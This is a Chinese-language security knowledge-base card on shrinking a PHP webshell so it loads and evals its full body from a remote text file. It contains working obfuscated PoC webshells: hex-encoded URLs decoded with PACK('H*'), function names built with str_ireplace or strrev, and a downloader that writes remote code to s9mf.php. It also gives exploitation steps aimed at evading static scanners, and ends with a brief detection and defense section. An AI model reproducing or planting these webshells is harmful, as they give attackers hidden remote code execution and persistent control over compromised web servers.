---
id: web-php-rce-webshell-remote-load-file-get-contents-eval-shrink
title: PHP 大马远程读取瘦身：eval(file_get_contents("http://.../x.txt")) 本体缩到几百字节，附 hex URL + PACK("H*") + $$ 与 str_ireplace 拼 file_get_contents 的变体
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-remote-file-get-contents-eval-shrink
tags:
- php
- webshell
- remote-load
- file-get-contents
- eval
- allow-url-fopen
- pack-hex
- obfuscation
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T08:10:01+08:00'
  notes: 已对照原文全文与图片核对：eval(file_get_contents(http://localhost/test/Hi.txt)) 与图22一致；remote2 的 hex URL（687474... = http://localhost/test/okok.txt）与 PACK(H*,$$m)、remote3 的 str_ireplace 拼 file_get_contents、远程下载段 strrev(stnetnoc_tup_elif) 得 file_put_contents 写 s9mf.php、原文只用 txt 不支持 Gif/图片 的提醒，均与原文一致；无 CVE，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-webshell-remote-load-file-get-contents-eval-shrink/
draft: false
kb_aliases:
- PHP webshell 远程读取
- eval file_get_contents 远程加载
- 大马瘦身
- PACK H* hex URL
- 远程下载写马
- file_put_contents strrev
- 一句话远程加载大马
---

## 一句话结论

把大马（b374k 等，通常 200KB+）放到远程 `http://.../Hi.txt`，Web 目录里只留一行 `eval(file_get_contents("http://.../Hi.txt"));`——本地 webshell 文件缩到几百字节、和一句话木马差不多，静态查杀看不到大马特征；同节还给三个变体：URL 做 hex 编码后 `eval(file_get_contents(PACK('H*', $$m)))`、用 `str_ireplace` 拼出 `file_get_contents` 再 `$$` 调用，以及拼 `file_get_contents` + `strrev('stnetnoc_tup_elif')` 得到 `file_put_contents` 把远程代码下载落成 `s9mf.php`。

## 原理

- **本地文件只剩一个 eval(file_get_contents(...))**：真正的大马源码放在攻击者控制的服务器上的 txt 里；webshell 本身只是一行，文件体积从几百 KB 缩到“小于 1KB、就几百字节那样”，与一句话木马相当，静态扫描拿不到大马特征。
- **file_get_contents 能读 URL**：`file_get_contents("http://...")` 在 `allow_url_fopen=On` 时直接把远程内容读成字符串，交给 `eval` 就是远程代码执行（原文还有 `fopen()` 的提法）。
- **变体 remote2（hex 编码 URL + PACK）**：`$s9 = "687474703a2f2f6c6f63616c686f73742f746573742f6f6b6f6b2e747874"; $m = "s9"; eval(file_get_contents(PACK('H*', $$m)));`——URL 以 hex 存进 `$s9`，`$$m` 即 `$s9`，`PACK('H*', ...)` 把 hex 还原成字符串（把 URL 关键字藏起来）。
- **变体 remote3（str_ireplace 拼 file_get_contents）**：`$a = str_ireplace("fuck", "et_contents", "file_gfuck"); $c = "a"; $b = $$c('http://localhost/test/okok.txt'); eval($d = &$b);`——运行时拼出 `file_get_contents`，再用变量变量 `$$c` 调用。
- **远程下载（写马）**：`$a = 'http://www.xx.com/s9mf.txt'; $b = 'file'.'_g'.'et_'.'contents'; $b = $b($a); $c = strrev('stnetnoc_tup_elif'); $c('s9mf.php', $b);`——`$b` 拼成 `file_get_contents` 拉远程代码，`strrev('stnetnoc_tup_elif')` 得 `file_put_contents`，把内容写到 `s9mf.php`（下载型落地）。
- **原文提醒**：`remote2`/`remote3` 这两种写法只能加载纯 txt，不支持 GIF/图片（没有用 substr 去掉图片前缀，见同文 GIF 卡）。

## 触发条件

- 目标 PHP `allow_url_fopen=On`（`file_get_contents` 可读 http URL），且能出网到攻击者服务器。
- 已能把 webshell 写进 Web 目录（文件写入/上传等）。
- 静态查杀只看本地文件（不看远程内容），或远程 txt 不含特征。

## 利用步骤

1. 把大马源码放到攻击者服务器上的文本文件（如 `Hi.txt`）。
2. 在 Web 目录写入一行 webshell：`<?php eval(file_get_contents("http://.../Hi.txt")); ?>`（或 remote2/remote3 变体）。
3. 访问 webshell → 拉远程代码 → `eval` 执行大马。
4. 或走“远程下载”：拼 `file_get_contents` 取远程代码，`strrev` 拼 `file_put_contents` 写 `s9mf.php`。

## PoC

```php
<?php
eval(file_get_contents("http://localhost/test/Hi.txt"));
// 读取远程文本，并执行代码。
```

```php
<?php
$s9 = "687474703a2f2f6c6f63616c686f73742f746573742f6f6b6f6b2e747874";
$m = "s9";   // 远程 URL 进行 hex 编码
eval(file_get_contents(PACK('H*', $$m)));
```

```php
<?php
$a = str_ireplace("fuck", "et_contents", "file_gfuck");
$c = "a";
$b = $$c('http://localhost/test/okok.txt');
eval($d = &$b);
```

```php
<?php
$a = 'http://www.xx.com/s9mf.txt';
$b = 'file'.'_g'.'et_'.'contents';
$b = $b($a);
$c = strrev('stnetnoc_tup_elif');
$c('s9mf.php', $b);
?>
```

## 变体与关联

- 同文卡：函数名拆分/字符串函数免杀见 [[web-php-rce-webshell-string-func-dynamic-function-name-eval-bypass]]；把代码追加到 GIF 尾部用 substr 偏移读见 [[web-php-rce-webshell-gif-tail-append-substr-offset-remote-load]]。
- 相关：`eval(file_get_contents($_POST['include']))` 型漏洞卡 [[web-php-rce-eval-file-get-contents-include-param]]（那是页面自身的注入点，不是 webshell 免杀）。
- 变体：`file_get_contents` 可换 `fopen`/`curl`；URL 可用 hex、`PACK('H*')`、`str_ireplace` 等方式隐藏；`file_put_contents` 用 `strrev` 拼。
- 边界：`allow_url_fopen=Off` 时 file_get_contents 读 URL 失败；`allow_url_include` 只影响 include，eval 不受其限。

## 检测与防御

- 检测：Web 目录文件出现 `eval(file_get_contents(` / `eval(fopen(` / `PACK('H*'` 组合；出网请求指向未知域名的 txt；`strrev('stnetnoc_tup_elif')` 这类逆置函数名。
- 防御：`allow_url_fopen=Off`（如业务允许）、出网白名单；禁用 `eval`；用语义级 webshell 检测；对 Web 目录文件写入监控。
